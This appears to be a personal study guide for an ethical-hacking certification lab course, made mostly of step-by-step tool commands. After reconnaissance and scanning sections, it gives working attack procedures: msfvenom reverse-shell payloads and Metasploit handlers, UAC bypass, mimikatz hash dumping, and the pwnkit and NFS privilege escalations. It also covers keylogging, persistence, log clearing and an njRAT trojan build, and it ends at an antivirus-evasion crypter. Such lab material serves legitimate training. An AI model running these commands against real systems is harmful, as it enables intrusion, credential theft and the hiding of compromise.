Contents
Practice questions and answers	4
Questions	4
Possible solutions	5
Notes	6
Guide	6
2. Footprinting and reconnaissance	6
Lab 1: Perform Footprinting Through Search Engines	6
Lab 2: Perform Footprinting Through Web Services	6
Lab 3: Perform Footprinting Through Social Networking Sites	7
Lab 4: Perform Website Footprinting	8
Lab 5: Perform Email Footprinting	9
Lab 6: Perform Whois Footprinting	9
Lab 7: Perform DNS Footprinting	10
Lab 8: Perform Networking Footprinting	10
3. Scanning Networks	10
Lab 1: Perform Host Discovery	10
Lab 2: Perform Port and Service Discovery	12
Lab 3: Perform OS Discovery	12
Lab 4: Scan beyond IDS and Firewall	14
Lab 5: Perform Networking Scanning using Various Scanning Tools	15
4. Enumeration	16
Lab 1: Perform NetBIOS Enumeration	16
Lab 2: Perform SNMP Enumeration	16
Lab 3: Perform LDAP Enumeration	17
Lab 4: Perform NFS Enumeration	18
Lab 5: Perform DNS Enumeration	19
Lab 6: Perform SMTP Enumeration	20
Lab 7: Perform RPC, SMB and FTP Enumeration	21
Lab 8: Perform Enumeration using Various Enumeration Tools	22
5. Vulnerability Analysis	22
Lab 2: Perform vulnerability assessment using various VA tools	22
6. System Hacking	24
Lab 1: Gain Access to the system	24
Lab 2: Perform privilege escalation to gain higher privileges	26
Lab 3: Maintain Remote Access and Hide Malicious Activities	34
Lab 4: Clear Logs to Hide the Evidence of Compromise	37
7. Malware Threats	39
Lab 1: Gain Access to the Target System using Trojans	39
Lab 2: Infect the Target System using a Virus	40
Lab 3: Perform Static Malware Analysis	41
Lab 4: Perform Dynamic Malware Analysis	42
8. Sniffing	43
Lab 1: Perform Active Sniffing	43
Lab 2: Perform Network Sniffing using Various Sniffing Tools	45
Lab 3: Detect Networking Sniffing	46
9. Social Engineering	47
Lab 1: Perform Social Engineering using Various Techniques	47
10. Denial-of-Service	48
Lab 1: Perform DoS and DDoS attacks using various techniques	48
11. Session Hijacking	48
12. Evading IDS, Firewalls and Honeypots	48
Lab 1: Perform intrusion detection using various tools	48
Lab 2: Evade Firewalls using various evasion techniques	48
13. Hacking Web Servers	50
Lab 1: Footprint the web server	50
Lab 2: Perform a Web Server Attack	53
14. Hacking Web Applications	54
Lab 1: Footprint the Web Infrastructure	54
Lab 2: Perform Web Application Attacks	56
15. SQL Injection	64
Lab 1: Perform SQL Injection Attacks	64
16. Hacking Wireless Networks	66
Lab 1: Perform Wireless Traffic Analysis	66
Lab 2: Perform Wireless Attacks	67
17. Hacking Mobile Platforms	67
Lab 1: Hack Android Devices	67
Lab 2: Secure Android Devices using Various Android Security Tools	70
18. IoT and OT Hacking	70
Lab 1: Perform Footprinting using various footpring techniques	70
Lab 2: Capture and analyze IoT Device Traffic	71
19. Cloud Computing	71
Lab 1: Perform S3 Bucket Enumeration using Various S3 Bucket Enumeration Tools	71
20. Cryptography	73
Lab 1: Encrypt the Information using various Cryptography Tools	73
Lab 2: Create a Self-signed Certificate	74
Lab 4: Perform Disk Encryption	75
Lab 5: Perform cryptanalysis using various cryptanalysis tools	75

 
Practice questions and answers
Questions
How many machines are active? 
nmap –sn –PE [target IP address range eg 10.10.1.10-23]
netdiscover –r [target IP address subnet 10.10.1.0/24]
Which machine has FTP server open? –Use nmap
nmap –p 21 –open [target IP address or range or subnet] (change 21 to other port no if necessary)
Find 2 secret files using FTP? –brute force FTP usernames and password?
Brute force Wordpress website user’s password –Use wpscan?
Basic scan: wpscan –url [target url]
Enumerate users: wpscan –url [target url] –enumerate u
Decode .hex file –Use cryptool
Which machine started DOS attack? 
Use wireshark to check PCAP file
Decode the given text using given secret –Use BCTextEncoder
Calculate SHA1 hash of a text 
Use Hashcalc.exe
Decrypt the hidden volume and find secret file –Use veracrypt
Crack the given hash 
Use hashes.com
Find secret or hidden file in image/file Use openstego/snow
Find a secret file in Android –Use ADB
Send data to firewall-blocked machine –Use covert TCP
Can use colasoft, hping3 or NetscanTools Pro?
What is the IP of the Windows X machine?
nmap –O [target IP range eg 10.10.1.0/24]
What is the version of the Linux Kernel?
nmap –O [target IP address]
How many Windows machines are there?
nmap –O [target IP range eg 10.10.1.0/24]
What is the password for user X of the FTP server?
What is user X's IBAN number?
Which user X's phone number? –Use sqlmap
What is the password hidden in the .jpeg file?


Possible solutions
Cracking Hash
To identify the hash: Hash Identifier
To crack hash: John the Ripper

Notes
 
Guide

2. Footprinting and reconnaissance
Lab 1: Perform Footprinting Through Search Engines
Gather information from video search engines: https://mattw.io/youtube-metadata/
Gather info from FTP search engines: https://www.searchftps.net/
Gather info from IoT search engines: https://www.shodan.io/

Lab 2: Perform Footprinting Through Web Services
Find company’s domains using Netcraft: https://www.netcraft.com/
Click menu icon on top right > Resources > Tools > Site Report

Gather personal info using PeekYou: https://www.peekyou.com/

Gather an email list using theHarvester
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd (to go to root folder) and enter
Type theHarvester –d microsoft.com –l 200 –b baidu 
(-d domain –l no of search results limit –b search engine)

Gather info using Deep and Dark Web Searching
Click on Start Tor Browser
Click Connect 

Determine target OS through passive footprinting: https://search.censys.io/?q=

Lab 3: Perform Footprinting Through Social Networking Sites
Gather info from LinkedIn using theHarverster
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd (to go to root folder) and enter
Type theHarvester –d microsoft –l 200 –b linkedin
(-d domain –l no of search results limit –b search engine)

Gather personal info from social network using Sherlock
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd (to go to root folder) and enter
Type cd sherlock to go to folder
Type python3 sherlock satya nadella and enter

Lab 4: Perform Website Footprinting
Gather info about a target website using Ping utility
Ping [www.google.com](http://www.google.com/) to get its IP address
Ping [www.google.com](http://www.google.com/) –f –l 1500 (-f do not fragment –l payload size: can help determine max frame size)

Gather info about a target website using Photon
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd Photon and enter
Type Python3 photon.py –u http://www.certifiedhacker.com/ and enter
Go to ParrotOS, click on Places > Home Folder
Go to Photon > [www.certifiedhacker.com](http://www.certifiedhacker.com/) folder > will find txt files with info

Gather info about a target website using Central Ops: https://centralops.net/

Gather info about a target website using GRecon
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd GRecon and enter
Type python3 grecon.py and enter
Type certifiedhacker.com in Set Traget
Grecon searches for available subdomains, login pages, directory listings etc


Gather a Wordlist from target website using CeWL
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Type cewl -d 2 –m 5 https://www.certifiedhacker.com/ and enter
(-d depth to spider the website –m minimum word length)
Type cewl -2 wordlist.txt –d 2 –m 5 https://www.certifiedhacker.com/ and enter
(to save word list to txt file)

Lab 5: Perform Email Footprinting
Gather info about a target using EmailTrackerPro
Install application
Copy email header and paste into details

Lab 6: Perform Whois Footprinting
Perform whois lookup: https://whois.domaintools.com/

Lab 7: Perform DNS Footprinting
Gather DNS info using command prompt nslookup
Type ns look up and enter
Type set type=a and enter
Type the target domain [www.certifiedhacker.com](http://www.certifiedhacker.com/) and enter (Get IP add)
Type set type=cname and enter
Type target domain certifiedhacker.com and enter (get authoritative name and email server)
Type set type=a and enter
Type the target domain ns1.bluehost.com and enter 

Gather DNS info using website: http://www.kloth.net/services/nslookup.php

Perform reverse DNS lookup: https://www.yougetsignal.com/

Lab 8: Perform Networking Footprinting
Locate the network range: https://www.arin.net/about/welcome/region/ key in IP address

Perform network tracerouting in Windows
Open command prompt, type tracert [www.certifiedhacker.com](http://www.certifiedhacker.com/)

3. Scanning Networks
Lab 1: Perform Host Discovery
Perform host discovery using Nmap
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type nmap –sn –PR [target IP address] (-sn disables port scan –PR perform ARP ping scan)
ARP response means host is active
Type nmap –sn –PU [target IP address] (–PU perform UDP ping scan)
UDP response means host is active, else returns host unreachable or TTL exceeded
Type nmap –sn –PE [target IP address] (–PE perform ICMP ECHO ping scan)
If host is alive, it will return an ICMP ECHO reply
Type nmap –sn –PE [target IP address range eg 10.10.1.10-23]
Type nmap –sn –PP [target IP address] (–PP perform ICMP timestamp ping scan)

 
Lab 2: Perform Port and Service Discovery
Perform port and service discovery using MegaPing
Install MegaPing
Select IP scanner on left pane
Key in IP address range and click start
Select Port Scanner on left pane
Key in target IP address, click add and then click start

Perform port and service discovery using NetScanTools Pro
Install NetScanTools Pro
Start NetScanTools Pro Demo
Select Manual Tools > Ping Scanner
Key in IP address range and click start
Select Manual Tools > Port Scanner
Key in target IP address, choose TCP Full Connect, click Scan Range of Ports

Explore various network scanning techniques using Nmap
Open Zenmap on Windows
Type nmap –sT – v [target IP address] in command and click scan
Open Zenmap on windows
Choose profile

Lab 3: Perform OS Discovery
Identify target system’s OS with TTL and TCP window sizes using wireshark
 
Open wireshark
Click on Ethernet
Start Pinging machines and look for reply
Look out for the TTL value on the specific packet
Source: 10.10.1.22, TTL=128, machine is Windows
Source: 10.10.1.9, TTL=64, machine is Ubuntu

Perform OS Discovery using Nmap Script Engine
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type nmap –A [target IP address] 
(-A executes aggressive scan, takes around 10 mins, will display OS, computer name, etc)
Type nmap –O [target IP address] (will show open ports)
Type nmap –script smb-os-discovery.nse [target IP address] (display OS, computer name)

Perform OS Discovery using Unicornscan
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Type unicornscan [target IP address]
TTL=128 is Windows, TTL=64 is Linux

Lab 4: Scan beyond IDS and Firewall
Using evasion techniques
nmap –f [target IP address] (fragmented packet)
nmap –g 80 [target IP address] (source port manipulation)
nmap –mtu 8 [target IP address] (max transmission unit of 8 bytes)
nmap –D RND:10 [target IP address] (decoy, random ip address)
nmap –sT –Pn –spoof-mac 0 [target IP address] (spoof mac address)

Create custom packets using Colasoft Packet Builder
Open colasoft
Click on Adapter on the top pane
Select adapter and click ok
Click on add button on top pane, choose template
Click send, start, close

Create custom UDP and TCP packets using Hping3
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Hping3 [target IP address] –udp –rand-source –data 500 (udp specifies type of packet can change)

Lab 5: Perform Networking Scanning using Various Scanning Tools
Scan a target network using Metasploit
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Type msfdb init and enter
Type service postgresql start
Type msfconsole
Type db_status
Type nmap –Pn –sS –A –oX Test 10.10.1.0/24 (scan for all hosts, takes around 5 mins)
Type db_import Test and enter
Type hosts and enter (show MAC, OS etc)
Type services (show services)
Type search portscan and enter
Type use auxiliary/scanner/portscan/syn and enter
•	set INTERFACE eth0
•	set PORTS 80
•	set RHOSTS 10.10.1.5-23
•	set THREADS 50
Type run and enter
Type use auxiliary/scanner/portscan/tcp and enter
Type set RHOSTS [target IP address] and enter
Type run and enter

4. Enumeration
Lab 1: Perform NetBIOS Enumeration
(collect info such as list of computers that belong to a domain, shared drives, policies, password)

Perform NetBIOS enumeration using Windows command prompt
Type nbtstat –a [target IP address] (display NetBIOS name)
Type nbstat –c (display contents of NetBIOS name cache)
Type net use (info about the target connection status, shared drive, network)

Perform NetBIOS enumeration using NetBIOS enumerator
Run NetBIOS Enumerator.exe
Key in IP range to scan, click Scan
Once finished, click on + icon for more details

Perform NetBIOS enumeration using NSE script
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type nmap –sV –v –script nbstat.nse [target IP address] (-sV service versions –v verbose)
Type nmap –sU –p 137 –script nbstat.nse [target IP address] (-sU UDP scan –p port no)

Lab 2: Perform SNMP Enumeration
(Extract info about network resources like hosts, routers, devices and network info such as ARP tables, routing tables, traffic statistics)

Perform SNMP enumeration using snmp-check
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Type nmap –sU –p 161 [target IP address] (-sU UDP scan on port 161 SNMP)
Type snmp-check [target IP address] (show sensitive info like sys info, network info, network IP, routing info, TCP connections, listening ports, processes, storage info, user accounts etc)

Perform SNMP enumeration using Network Scanner
Run network scanner.exe
Click on Options > Remote SNMP > Mark All
Key in IP range to scan and click start scanning
Select target IP address, click on Properties to display info (IP address, MAC, host name etc)
To view shared folders or shared drive, click on + icon

Perform SNMP Enumeration using SnmpWalk
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type nmap –sU –p 161 –script=snmp-sysdescr [target IP address] (show server type, OS details)
Type nmap –sU –p 161 –script=snmp-processes [target IP address] (show processes and associated port)
Type nmap –sU –p 161 –script=snmp-win32-software [target IP address] (show running appplications)
Type nmap –sU –p 161 –script=snmp-interfaces [target IP address] (show network interfaces, OS, apps)

Lab 3: Perform LDAP Enumeration
(Provides assess directory listings within Active Directory to show logically structured information of a network, from lists of printers to corporate email directories similar to org chart)

Perform LDAP Enumeration using AD Explorer
Run ADExplorer.exe
Key in [target IP address] in Connect to: field
Go to DC=xxx, then CN=Users
Click on username, properties will be shown on the right pane
Click on attribute > Modify

Perform LDAP enumeration using ldapsearch
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type ldapsearch –h [target IP address] –x –s base namingcontexts (-x simple auth –s specify scope)
Type ldapsearch –h [target IP address] –x –b “DC=CEH,DC=com”
Type ldapsearch –x –h [target IP address] –b “DC=CEH,DC=com” “objectclass=*”

Lab 4: Perform NFS Enumeration
(To identify exported directories and extract a list of clients connected to the server, along with IP addresses and shared data associated with them)

Perform NFS enumeration using RPCScan and SuperEnum
This is to enable NFS service:
Log into Server and open Server Manager
Click on Add roles and features, click next until the Server Roles page
Expand File and Storage services, select Server for NFS, then click next 
At the Confirmation page, click Install
Once completed, click Close
Now to the real deal:
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type nmap –p 2049 [target IP address]
Type cd SuperEnum
Type echo “10.10.1.19” >> Target.txt (can key in multiple IP address for targeting)
Type ./superenum > Enter IP List: key in Target.txt (takes about 15-20 mins)
Type cd ..
Type RPCScan
Type python3 epc-scan.py [target IP address] --rpc

Lab 5: Perform DNS Enumeration
(Get info such as DNS server names, hostnames, machine names, usernames, IP address etc)

Perform DNS enumeration using zone transfer
For Linux:
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Type dig ns [target domain eg [www.certifiedhacker.com](http://www.certifiedhacker.com/)]
Type dig ns @[name server] [target domain] axfr
For Windows:
Open cmd
Type nslookup
Type set querytype=soa
Type [target domain eg certifiedhacker.com]
Type ls -d [name server]

Perform DNS enumeration using DNSSEC Zone Walking
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd dnsrecon
Type chmod +x. /dnsrecon.py
Type ./dnsrecon.py -h
Type ./ dnsrecon.py -d [target domain eg [www.certifiedhacker.com](http://www.certifiedhacker.com/)] -z

Perform DNS enumeration using Nmap
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type nmap –script=broadcast-dns-service-discovery [target domain eg certifiedhacker.com] -show ports
Type nmap -T4 -p 53 –script dns-brute [target domain] -show IP addresses
Type nmap –script dns-srv-enum –script.args “dns-srv-enum.domain=’[target domain]’”

Lab 6: Perform SMTP Enumeration
Perform SMTP enumeration using Nmap
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type nmap -p 25 --script=smtp-enum-users [target IP address]
Type nmap -p 25 –script=smtp-open-relay [target IP address]
Type nmap -p 25 –script=smtp-commands [target IP address]

Lab 7: Perform RPC, SMB and FTP Enumeration
Perform SMB and RPC enumeration using NetScanTools Pro
Open NetScanTools Pro
Click Manual Tools > SMB Scanner on the left pane
Click Start SMB Scanner (External app)
Click Edit target list
Add [target IP address] to list, then click OK
Click Edit share login credentials
Key in username and password to list and click ok
Click Get SMB Versions
Click on IP address, click view shares for more info
Click Manual Tools > *nix RPC info
Key in [target IP address] and click Dump portmap

Perform RPC, SMB and FTP enumeration using Nmap
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Type nmap -p 21 [target IP address] (for FTP)
Type nmap -T4 -A [target IP address] (for RPC)
Type nmap -p [target port eg 445] -A [target IP address] (for SMB)

Lab 8: Perform Enumeration using Various Enumeration Tools
Enumerate network resources using Advanced IP Scanner
Open Advanced IP Scanner
Define IP address range to scan
Click scan button
Click on host, then click on tools to explore options

Enumerate information from Windows and Samba hsots using Enum4linux
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd and enter
Type enum4linux -u username -p password -n [target IP address] (display NetBIOS info)
Type enum4linux -u username -p password -U [target IP address] (retrieve userlist)
Type enum4linux -u username -p password -o [target IP address] (display OS info)
Type enum4linux -u username -p password -P [target IP address] (display password policy)
Type enum4linux -u username -p password -G [target IP address] (retrieve group and member list)
Type enum4linux -u username -p password -S [target IP address] (retrieve share list)

5. Vulnerability Analysis
Lab 2: Perform vulnerability assessment using various VA tools
Perform VA with OpenVAS
Start OpenVAS (Greenbone V Manager Service)
Key in password
Once initialized, open Firefox and key in https://127.0.0.1:9392/
Login with admin/password
Navigate to Scans > Tasks
Mouse over to wand icon at top left and choose Task Wizard
Key in [target IP address] and start scan (takes about 20 mins)
<< skipped – taking too long >>

Perform VA with Nessus
Launch Edge and go to https://localhost:8834/
Login with Admin/password
Click on Resources > Policies > Create a new policy
Click on Advanced Scan and fill up the name and desc
Click on Discovery > Host Discovert on the left pane, switch off remote host ping
Click on Port Scanning and tick Verify open TCP ports
Click on Advanced on the left pane, set Max number of concurrent TCP per host and scan to Unlimited
Click Credentials tab, click on Windows
Specify username and password
Click on Plugins tab, click on Save
Click on Scan on top pane,  click on Create a new scan
Go to User define tab and select newly created scan
Key in the [target IP address]
Go to schedule on left pane, make sure it is disabled
Press arrow down icon next to save, click on Launch to start scan (takes about 20 mins)
Click local network to view results

Perform Web Servers and Applications VA using Nikto
Login to Parrot OS
Open nikto, key in admin password
Type nikto -h [target website] -Tuning x
Type nikto -h [target website] -Cgidirs all (scans CGI directory)

6. System Hacking
Lab 1: Gain Access to the system
Perform active online attack to crack system password using Responder and John the Ripper
(LLMNR, NBT-NS, MDNS poisoner to extract system info such as OS and  client version, client IP and NTLM credentials)
Open terminal
Type cd Responder and enter
Type chmod +x ./Responder.py
Type sudo python2 ./Responder.py -I eth0 then key in password and enter (-I interface)
Hash of password will be saved in a .txt file in Home/Responder/logs
Install John the Ripper to crack hash: type sudo snap install john-the-ripper, key in password and enter
Type sudo john /home/ubuntu/Responder/logs/[log file name] 
Once decrypted, password will be shown in plaintext

Audit system passwords using L0phtcrack
Open L0phtcrack 7
Click menu > Password Auditing Wizard
In Choose target system type, choose Windows and click next
In Windows import type, choose a remote machine and click next
In host, key in IP address of remote machine
Select user specific user credentials and key in username and password, and domain
In Choose audit type, choose thorough password audit and click next
In report options, select generate report and make sure CSV is selected, along with both Display options
Change report file location to Desktop and click next
Click to summary and Finish
Results will show cracked passwords of users

Exploit client-side vulnerabilities and establish a VNC session
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type msfvenom -p windows/meterpreter/reverse_tc --platform windows -a x86 -f exe LHOST=[IP Address of Host Machine aka attacker] LPORT=444 -o /home/attacker/Desktop/Test.exe
(to generate a malicious Test.exe file)
Type service apache2 start
Type msfconsole (to launch Metasploit)
Type use exploit/multi/handler and enter
To set payload, enter set payload windows/meterpreter/reverse_tcp
Type set LHOST 10.10.1.13
Type set LPORT 444
To start listening, type exploit
(At this stage, victim have to download and run text.exe and session will be created)
Type sysinfo to confirm session has been created in the meterpreter shell
Type upload /root/PowerSploit/Privesc/PowerUp.ps1 PowerUp.ps1 and enter
Type shell
Type powershell -ExecutionPolicy Bypass  -Command “. .\PowerUp.ps1;Invoke-AllChecks”
Type exit and enter
In meterpreter, type run vnc 

Lab 2: Perform privilege escalation to gain higher privileges
Escalate privileges using privilege escalation tools and exploit client-side vulnerabilities
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd 
Type msfvenom -p windows/meterpreter/reverse_tcp --platform windows -a x86 -e x86/shikata_ga_nai -b "\x00" LHOST=[host machine IP address] -f exe > /home/attacker/Desktop/Exploit.exe
(create malicious file Exploit.exe)
Type service apache2 start
Type msfconsole (to launch Metasploit)
Type use exploit/multi/handler
Type set payload windows/meterpreter/reverse_tcp
Type set LHOST 10.10.1.13
Type exploit -j -z (to start handler)
(At this stage, victim have to download and run exploit.exe and session will be created)
Type sessions -I 1 (where 1 is the session id number)
Type getuid (to verify user current identity)
(At this stage, copy BeRoot folder to desktop)
Type upload /home/attacker/Desktop/BeRoot/beRoot.exe
Type shell (to assume Windows machine identity)
Type exit 
(At this stage, copy Seatbelt.exe to desktop)
Type upload /home/attacker/Desktop/Seatbelt.exe
Type shell
Type Seatbelt.exe -group=system (get info on AntiVirus, AppLocker etc)
Type Seatbelt.exe -group=user 
Type Seatblet.exe -group-misc
 
Type exit
Type background
Type use exploit/windows/local/bypassuac_fodhelper
Type set SESSION 1
Type set payload windows/meterpreter/reverse_tcp
 
Type set LHOST 10.10.1.13
Type set TARGET 0
Type exploit
Type getuid (to verify user current identity, showing admin)
Type getsystem -t 1
Type getuid (to verify user current identity, showing authority)
Type run post/windows/gather/smart_hashdump
Type clearev (clear event logs)

Hack a windows machine using Metasploit and perform post-exploitation using meterpreter
Log into to ParrotOS
Open the MATE terminal
Type sudo su (for root user access) and enter
Type cd
Type msfvenom -p windows/meterpreter/reverse_tcp –platform windows -a x86 -e x86/shikata_ga_nai -b “\x00” LHOST=[localhost IP eg 10.10.1.13] -f exe > /home/attacker/Desktop/Backdoor.exe (this will generate malicious file Backdoor at desktop, now we need to send this file to target)
Type cp /home/attacker/Desktop/Backdoor.exe /var/www/html/share (copy file to folder)
Type service apache2 start (start apache server)
Type msfconsole and enter
Type use exploit/multi/handler and enter
Type set payload windows/meterpreter/reverse_tcp
Type set LHOST 10.10.1.13
Type show options (lets you know the listening port)
Type exploit -j -z (start the handler)
Now send backdoor.exe to the target PC
After session started:
Type sessions -I 1
Type sysinfo (displayed machine info such as PC name, OS and domain)
Type ipconfig (displayed networking info)
Type getuid
Type pwd (present working directory I think)
Type ls (list files)
Type cat [filename.txt] (to read content)
Type timestomp [filename.txt] 
Type timestomp [filename.txt] -m “02/11/2018 08:10:03” (modify modified datetime)
Type cd C:/ (go back parent directory)
Type pwd (check present working directory)
Type search -f [filename.extension for eg pagefile.sys]
Type keyscan_start (start logging target machine)
Type keyscan_dump (reveal key logged)
Type idletime (display idle time on system)
Type shell
Type dir /a:h (retrieve directory names with hidden values)
Type sc queryex type=service state=all (list all available services)
Type netsh firewall show state (display firewall state)
Type netsh firewall show config (current firewall settings)
Type wmic /node:”” product get name,version,vendor
Type wmic useraccount get name, sid (retrieve login and and SID)
Type wmic os where Primary=’True’ reboot (reboot target PC)
 

Escalate privileges by exploiting vulnerability in pkexec
Log into to ParrotOS
Open the MATE terminal
Type whoami (check if we have root access)
Type mkdir /tmp/pwnkit
Type mv CVE-2021-4043 /tmp/pwnkit
Type cd /tmp/pwnkit/CVE-2021-4034
Type make
Type ./cve-2021-4034
Type whoami (confirm root is achieved)

Escalate privileges in linux machine by exploiting misconfigured NFS
Log into to Ubuntu
Open the terminal
Type sudo apt-get update
Type sudo apt install nfs-kernel-server
Type sudo nano /etc/exports
In the editor, type /home *(rw,no_root_squash) 
 
Press Ctrl+S and Ctrl-x
Type sudo /etc/init.d/nfs-kernel-server restart
Now switch to ParrotOS
Log into to ParrotOS
Open the MATE terminal
Type nmap -sV 10.10.1.9
Type sudo apt-get install nfs-common
Type showmount -e 10.10.1.9
Type mkdir /tmp/nfs
Type sudo mount -t nfs 10.10.1.9:/home /tmp/nfs
Type cd /tmp/nfs
Type sudo cp /bin/bash .
Type sudo chmod +s bash
Type ls -la bash
Type sudo df -h
Type ssh -l ubuntu 10.10.1.9
Type cd /home
Type ls
Type ./bash -p (open a bash shell in the target)
Type id (get id of user)
Type whoami (check for root access)
Type cp /bin/nano .
Type chmod 4777 nano
Type ls -la nano
Type cd /home
Type ls
Type ./nano -p /etc/shadow (file shows the hashes of all users, copy hash and crack with john the ripper or hashcat tools to get the password of desired user)
Type ctrl-x (to close)
Type cat /etc/crontab (for running cronjobs)
Type ps -ef (view current processed with PIDs)
Type find / -name “*.txt” -ls 2> /dev/null (find .txt files)
Type route -n (view host/network names)
Type find / -perm -4000 -ls 2> /dev/null

Escalate privileges to gather hashdump using mimikatz
Log into to ParrotOS
Open the MATE terminal
Type sudo su
Type cd
Type msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Desktop/backdoor.exe
 
Type cp /home/attacker/Desktop/backdoor.exe /var/www/html/share/
Type service apache2 start
Type msfconsole
Type use exploit/multi/handler
Type set payload windows/meterpreter/reverse_tcp
Type set lhost 10.10.1.13
Type set lport 444
Type run
(At this stage, target have to download and run backdoor.exe)
Type sysinfo (for machine name, OS etc)
Type getuid
Type background
Type use exploit/windows/local/bypassuac_fodhelper
Type set session 1
Type show options
Type set LHOST 10.10.1.13
Type set TARGET0
Type exploit
Type getsystem -t 1 (to elevate privileges)
Type getuid
Type load kiwi (to load mimikatz)
Type help kiwi
Type lsa_dump_sam (load NTLM hash of all users)
Type lsa_dump_secrets 
Type password_change -u [account ie Admin] -n [account NTLM hash] -P [new password]

Lab 3: Maintain Remote Access and Hide Malicious Activities
Hide files using NTFS streams
Log into Windows Server 2019
Go to C and create new folder call magic
Copy calc.exe from C:\Windows\System32 to magic folder
Open command prompt
Type cd C:\magic
Type notepad readme.txt
Type some text and save the file
Type type c:\magic\calc.exe > c:\magic\readme.txt:calc.exe (hide calc.exe inside readme.txt)
Go to magic folder and deleted calc.exe
Type mklink backdoor.exe readme.txt:calc.exe
Type backdoor.exe

Hide data using white space steganography
Log into Windows 11
Go to Whitespace Steganography Tools folder and copy Snow folder to desktop
Create a readme.txt with text and save in Snow folder where snow.exe is located
Type cmd
Type cd C:\Users\Admin\Desktop\Snow
Type snow -C -m “text text text” -p “magic” readme.txt readme2.txt (new text is hidden in readme2 with readme original text)
Type snow -C -p “magic” readme2.txt (reveals hidden text)

Image steganography using OpenStego 
Login to Windows Server 2019
Launch OpenStego
Click the … button next to Message file
Select the .txt file with the sensitive information
Click the … button next to Cover file
Select the image file for cover
Click the … button next to Output stego file
Save file at Desktop
Click Hide Data button, now txt is embedded into image file
Now open OpenStego and click on Extract Data
Click the … button next to Input stego file
Select the encrypted file
Click the … button next to Output folder and select Desktop
Click Extract Data, hidden file is saved in Desktop

Maintain persistence by abusing boot or logon autostart execution
Log into to ParrotOS
Open the MATE terminal
Type sudo su
Type cd
Type msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Desktop/exploit.exe
Type cp /home/attacker/Desktop/exploit.exe /var/www/html/share
Type service apache2 start
Type msfconsole
Type use exploit/multi/handler
Type set payload windows/meterpreter/reverse_tcp
Type lhost 10.10.1.13
Type lport 444
Type run
(At this stage, target have to download and run exploit.exe)
Type getuid
Type background
Type use exploit/windows/local/bypassuac_fodhelper
Type set session 1
Type show options
Type set LHOST 10.10.1.13
Type set TARGET 0
Type exploit
Type getsystem -t 1
Type cd “C:\\ProgramData\\Start Menu\\Programs\\Startup”
Type pwd
Open new terminal
Type msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport-8080 -f exe > payload.exe
Go back to original terminal
Open new terminal with root 
Type msfconsole
Type use exploit/multi/handler
Type set payload windows/meterpreter/reverse_tcp
Type set lhost 10.10.1.13
Type set lport 8080
Type exploit

Lab 4: Clear Logs to Hide the Evidence of Compromise
View, Enable and Clear Audit Policies using Audipol
Login into Windows 11
Type cmd and Run as Admin
Type auditpol /get /category:*
Type auditpol /set /category:”system”,”account logon” /success:enable /failure:enable
Type auditpol /get /category:*
Type auditpol /clear /y
Type auditpol /get /category:*

Clear windows machine logs using various utilities
Login to Windows 11
Go to Clear_event_Viewer_logs.bat and run as Admin
Type cmd and run as admin
Type wevtutil el
Type wevtutil cl [log_name ie security, application, system]
Type cipher /w:[Drive or folder]

Clear Linux machine logs using BASH shell
Log into to ParrotOS
Open the MATE terminal
Type export HISTSIZE=0 (disable save history)
Type history -c
Type history -w
Type shred ~/.bash_history
Type more ~/.bash_history
Type shred ~/.bash_history && cat/dev/null > .bash_history && history -c && exit

Hiding artifacts in windows and linux machine
Log into Windows 11
Run cmd as admin
Type cd C:\Users\Admin\Desktop
Type mkdir Test
Type attrib +h +s +r Test (to hide folder)
Type attrib -h -s -r Test (to show folder)
Type net user Test /add
Type net user Test /active:yes
Type net user Test /active:no
Log into ParrotOS
Type cd Desktop
Type mkdir Test
Type cd Test
Type >> Sample.txt
Type touch Sample.txt
Type ls
Type touch .Secret.txt
Type ls -al (can see Secret.txt)

7. Malware Threats
Lab 1: Gain Access to the Target System using Trojans
Gain control over victim machine using the njRAT RAT Trojan
Log into Windows 11
Open njRAT
Click start and click on Builder
Enter the host IP in host field, check Registry StarUp, and click Build
Save as Test.exe at Desktop
Transfer file to Shared Folder
Login to Windows Server 2022
Copy Test.exe from Shared Folder to Desktop
Run Text.exe
Switch back to Windows 11
Right click on target machine and click Manager (you will see File Directory)
Click on Process Manager (can kill, delete or restart any app)
Click on Connection (can kill any connection)
Click on Registry (can see Editor)
Click on Remote Shell (cmd)
Click on Service (see all services)
Close manager
Right click on target machine and select Remote Desktop (see remote desktop)
Right click on target machine and select keylogger (see keylogger)
Right click on target machine and select Open Chat (chatbox)
Even if target reboots, persistence connection is established

Hide a trojan using SwayzCryptor and make it undetectable to various AV 
Open SwayzCryptor.exe
